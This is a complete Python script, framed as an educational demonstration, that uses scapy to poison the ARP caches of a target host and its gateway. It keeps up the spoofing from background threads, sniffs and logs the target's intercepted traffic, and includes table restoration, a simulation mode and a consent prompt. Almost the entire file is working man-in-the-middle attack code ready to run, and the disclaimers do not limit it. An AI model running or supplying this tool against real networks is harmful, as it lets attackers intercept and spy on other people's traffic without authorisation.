#!/usr/bin/env python3
"""
ARP Spoofing Demonstration - Educational Purpose Only
Shows how ARP cache poisoning works and demonstrates MITM attacks
"""

import scapy.all as scapy
import time
import sys
import os
import argparse
import signal
import threading
import logging
from datetime import datetime
import netifaces
import ipaddress

# Set up logging
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s',
    handlers=[
        logging.FileHandler('arp_spoof.log'),
        logging.StreamHandler()
    ]
)
logger = logging.getLogger(__name__)

# Global variables for graceful shutdown
running = True
sent_packets = 0
packet_threads = []

def check_root():
    """Check if the script is running with root privileges"""
    if os.geteuid() != 0:
        logger.error("This script requires root privileges to send packets")
        logger.error("Please run with: sudo python3 arp_spoof.py")
        sys.exit(1)

def validate_ip(ip):
    """Validate if the IP address is in correct format"""
    try:
        ipaddress.ip_address(ip)
        return True
    except ValueError:
        logger.error(f"Invalid IP address: {ip}")
        return False

def get_default_gateway():
    """Get the default gateway IP address"""
    try:
        gateways = netifaces.gateways()
        default_gateway = gateways['default'][netifaces.AF_INET][0]
        return default_gateway
    except (KeyError, IndexError):
        logger.error("Could not determine default gateway")
        return None

def get_local_ip(interface):
    """Get local IP address for the specified interface"""
    try:
        addrs = netifaces.ifaddresses(interface)
        return addrs[netifaces.AF_INET][0]['addr']
    except (KeyError, IndexError, ValueError):
        logger.error(f"Could not get IP address for interface {interface}")
        return None

def list_interfaces():
    """List all available network interfaces"""
    interfaces = netifaces.interfaces()
    logger.info("Available network interfaces:")
    for interface in interfaces:
        if interface != 'lo':  # Skip loopback
            logger.info(f"  - {interface}")

def get_mac(ip, interface=None):
    """Get MAC address of target IP using ARP request"""
    try:
        logger.info(f"Getting MAC address for {ip}")
        arp_request = scapy.ARP(pdst=ip)
        broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
        arp_request_broadcast = broadcast/arp_request
        
        # Use specified interface if provided
        if interface:
            answered = scapy.srp(arp_request_broadcast, timeout=2, verbose=False, iface=interface)[0]
        else:
            answered = scapy.srp(arp_request_broadcast, timeout=2, verbose=False)[0]
        
        if answered:
            mac = answered[0][1].hwsrc
            logger.info(f"MAC address for {ip}: {mac}")
            return mac
        else:
            logger.error(f"Could not find MAC for {ip}")
            return None
    except Exception as e:
        logger.error(f"Error getting MAC address: {str(e)}")
        return None

def arp_spoof(target_ip, spoof_ip, interface=None):
    """Send ARP response to poison cache"""
    global sent_packets
    
    try:
        target_mac = get_mac(target_ip, interface)
        if not target_mac:
            logger.error(f"Could not find MAC for {target_ip}")
            return False
        
        packet = scapy.ARP(
            op=2,  # 2 = ARP response
            pdst=target_ip,
            hwdst=target_mac,
            psrc=spoof_ip
        )
        
        if interface:
            scapy.send(packet, verbose=False, iface=interface)
        else:
            scapy.send(packet, verbose=False)
        
        sent_packets += 1
        return True
    except Exception as e:
        logger.error(f"Error sending ARP packet: {str(e)}")
        return False

def restore(destination_ip, source_ip, interface=None):
    """Restore ARP tables to original state"""
    try:
        destination_mac = get_mac(destination_ip, interface)
        source_mac = get_mac(source_ip, interface)
        
        if destination_mac and source_mac:
            packet = scapy.ARP(
                op=2,
                pdst=destination_ip,
                hwdst=destination_mac,
                psrc=source_ip,
                hwsrc=source_mac
            )
            
            if interface:
                scapy.send(packet, count=4, verbose=False, iface=interface)
            else:
                scapy.send(packet, count=4, verbose=False)
            
            logger.info(f"Restored ARP entry for {destination_ip} -> {source_ip}")
            return True
        else:
            logger.error("Could not restore ARP tables - missing MAC addresses")
            return False
    except Exception as e:
        logger.error(f"Error restoring ARP tables: {str(e)}")
        return False

def verify_spoof(target_ip, spoof_ip):
    """Verify if ARP spoofing was successful by checking the target's ARP table"""
    try:
        target_mac = get_mac(target_ip)
        spoof_mac = get_mac(spoof_ip)
        
        if target_mac and spoof_mac:
            # Send an ARP request to see what MAC is associated with spoof_ip
            arp_request = scapy.ARP(pdst=target_ip, psrc=spoof_ip)
            broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
            arp_request_broadcast = broadcast/arp_request
            answered = scapy.srp(arp_request_broadcast, timeout=1, verbose=False)[0]
            
            if answered:
                # Check if the target now associates our MAC with the spoof IP
                if answered[0][1].hwsrc == spoof_mac:
                    logger.info(f"ARP spoofing verified: {target_ip} associates {spoof_ip} with {spoof_mac}")
                    return True
        
        logger.warning("Could not verify ARP spoofing")
        return False
    except Exception as e:
        logger.error(f"Error verifying spoof: {str(e)}")
        return False

def packet_sniffer(interface, target_ip, count=100):
    """Capture packets to demonstrate MITM attack"""
    try:
        logger.info(f"Starting packet capture on {interface} for {count} packets")
        packets = scapy.sniff(iface=interface, count=count, 
                             filter=f"host {target_ip}",
                             store=True)
        
        # Log captured packets
        logger.info(f"Captured {len(packets)} packets")
        for i, packet in enumerate(packets):
            if packet.haslayer(scapy.IP):
                logger.info(f"Packet {i+1}: {packet[scapy.IP].src} -> {packet[scapy.IP].dst}")
                if packet.haslayer(scapy.TCP):
                    logger.info(f"  TCP Port: {packet[scapy.TCP].sport} -> {packet[scapy.TCP].dport}")
                if packet.haslayer(scapy.UDP):
                    logger.info(f"  UDP Port: {packet[scapy.UDP].sport} -> {packet[scapy.UDP].dport}")
        
        return packets
    except Exception as e:
        logger.error(f"Error in packet sniffer: {str(e)}")
        return []

def spoof_thread(target_ip, gateway_ip, interval, interface):
    """Thread function to continuously send ARP packets"""
    global running
    
    while running:
        success1 = arp_spoof(target_ip, gateway_ip, interface)
        success2 = arp_spoof(gateway_ip, target_ip, interface)
        
        if not success1 or not success2:
            logger.error("Failed to send ARP packets")
        
        time.sleep(interval)

def signal_handler(sig, frame):
    """Handle Ctrl+C gracefully"""
    global running
    logger.info("\n[*] Detected Ctrl+C")
    logger.info("[*] Restoring ARP tables...")
    running = False

def demo_arp_spoofing(target_ip, gateway_ip, interface, interval, capture_packets, simulation_mode):
    """Main function for ARP spoofing demonstration"""
    global running, packet_threads
    
    if not simulation_mode:
        # Verify targets exist
        target_mac = get_mac(target_ip, interface)
        gateway_mac = get_mac(gateway_ip, interface)
        
        if not target_mac:
            logger.error(f"Target {target_ip} is not responding to ARP requests")
            return
        
        if not gateway_mac:
            logger.error(f"Gateway {gateway_ip} is not responding to ARP requests")
            return
        
        logger.info(f"[*] Target MAC: {target_mac}")
        logger.info(f"[*] Gateway MAC: {gateway_mac}")
        
        # Start spoofing threads
        logger.info("[*] Starting ARP spoofing threads...")
        
        # Thread for target
        t1 = threading.Thread(target=spoof_thread, args=(target_ip, gateway_ip, interval, interface))
        t1.daemon = True
        t1.start()
        packet_threads.append(t1)
        
        # Thread for gateway
        t2 = threading.Thread(target=spoof_thread, args=(gateway_ip, target_ip, interval, interface))
        t2.daemon = True
        t2.start()
        packet_threads.append(t2)
        
        # Wait a bit for spoofing to take effect
        time.sleep(3)
        
        # Verify spoofing
        verify_spoof(target_ip, gateway_ip)
        
        # Capture packets if requested
        if capture_packets > 0:
            packet_sniffer(interface, target_ip, capture_packets)
        
        # Main loop
        try:
            while running:
                time.sleep(1)
                # Print status every 10 seconds
                if sent_packets % 10 == 0:
                    logger.info(f"[*] Packets sent: {sent_packets}")
        except KeyboardInterrupt:
            signal_handler(None, None)
        
        # Restore ARP tables
        restore(target_ip, gateway_ip, interface)
        restore(gateway_ip, target_ip, interface)
        logger.info("[*] ARP tables restored")
    else:
        # Simulation mode - don't actually send packets
        logger.info("[*] Running in simulation mode - no actual packets will be sent")
        logger.info(f"[*] Would target: {target_ip}")
        logger.info(f"[*] Would spoof as: {gateway_ip}")
        logger.info(f"[*] Would use interface: {interface}")
        
        try:
            i = 0
            while running:
                time.sleep(1)
                i += 1
                if i % 5 == 0:
                    logger.info(f"[*] Simulation running for {i} seconds...")
        except KeyboardInterrupt:
            signal_handler(None, None)
        
        logger.info("[*] Simulation ended")

def main():
    """Main function to parse arguments and run the demonstration"""
    global running
    
    # Check if running as root
    check_root()
    
    # Set up argument parser
    parser = argparse.ArgumentParser(
        description="ARP Spoofing Demonstration - Educational Purpose Only",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python3 arp_spoof.py -t 192.168.1.100 -g 192.168.1.1
  python3 arp_spoof.py -t 192.168.1.100 --auto-gateway
  python3 arp_spoof.py -t 192.168.1.100 -g 192.168.1.1 -i eth0 -c 50
  python3 arp_spoof.py -t 192.168.1.100 -g 192.168.1.1 --simulation
        """
    )
    
    parser.add_argument("-t", "--target", required=True, 
                       help="Target IP address to ARP poison")
    parser.add_argument("-g", "--gateway", 
                       help="Gateway IP address (or use --auto-gateway)")
    parser.add_argument("--auto-gateway", action="store_true",
                       help="Automatically detect the default gateway")
    parser.add_argument("-i", "--interface", default=None,
                       help="Network interface to use (default: auto-detect)")
    parser.add_argument("-l", "--list-interfaces", action="store_true",
                       help="List available network interfaces and exit")
    parser.add_argument("-c", "--capture", type=int, default=0,
                       help="Number of packets to capture to demonstrate MITM (default: 0)")
    parser.add_argument("-s", "--simulation", action="store_true",
                       help="Run in simulation mode without sending actual packets")
    parser.add_argument("--interval", type=float, default=2.0,
                       help="Interval in seconds between ARP packets (default: 2.0)")
    
    args = parser.parse_args()
    
    # List interfaces if requested
    if args.list_interfaces:
        list_interfaces()
        return
    
    # Validate target IP
    if not validate_ip(args.target):
        return
    
    # Get gateway IP
    gateway_ip = args.gateway
    if not gateway_ip:
        if args.auto_gateway:
            gateway_ip = get_default_gateway()
            if not gateway_ip:
                logger.error("Could not determine default gateway")
                return
        else:
            logger.error("Gateway IP required (use -g or --auto-gateway)")
            return
    
    # Validate gateway IP
    if not validate_ip(gateway_ip):
        return
    
    # Get network interface
    interface = args.interface
    if not interface:
        # Try to auto-detect interface
        try:
            interface = scapy.conf.iface
            logger.info(f"Using auto-detected interface: {interface}")
        except:
            logger.error("Could not auto-detect network interface")
            logger.error("Please specify with -i option")
            return
    
    # Print educational warnings
    print("="*60)
    print("EDUCATIONAL DEMONSTRATION ONLY")
    print("USE ONLY IN AUTHORIZED LAB ENVIRONMENTS")
    print("="*60)
    
    if not args.simulation:
        response = input("Do you understand and accept responsibility? (yes/no): ").lower()
        if response != "yes":
            logger.info("Demonstration cancelled")
            return
    
    # Set up signal handler for graceful shutdown
    signal.signal(signal.SIGINT, signal_handler)
    
    # Start the demonstration
    demo_arp_spoofing(args.target, gateway_ip, interface, args.interval, args.capture, args.simulation)

if __name__ == "__main__":
    main()